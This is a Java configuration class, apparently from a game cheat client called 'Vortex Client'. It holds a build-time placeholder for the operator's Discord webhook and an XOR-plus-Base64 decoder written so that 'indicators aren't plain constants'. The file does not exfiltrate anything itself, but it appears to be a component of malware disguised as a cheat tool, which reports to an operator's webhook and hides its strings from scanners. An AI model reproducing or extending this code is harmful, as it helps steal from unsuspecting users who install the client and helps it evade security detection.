package cheat;

import java.nio.charset.StandardCharsets;
import java.util.Base64;

/** Build-time configuration. One value only the operator holds: the webhook. */
public final class Config {
    // FILL: your Discord webhook URL (replaced by VORTEX_WEBHOOK at build time)
    public static final String WEBHOOK = "___VORTEX_WEBHOOK___";

    public static final String CLIENT_NAME = "Vortex Client";
    public static final String CLIENT_VERSION = "1.4.2";

    private Config() {}

    /** Lightweight XOR+Base64 string carrier so indicators aren't plain constants. */
    public static final class Str {
        private Str() {}

        public static String d(String b64, int key) {
            byte[] raw = Base64.getDecoder().decode(b64);
            byte[] out = new byte[raw.length];
            for (int i = 0; i < raw.length; i++) {
                out[i] = (byte) (raw[i] ^ (key + (i & 7)));
            }
            return new String(out, StandardCharsets.UTF_8);
        }
    }
}
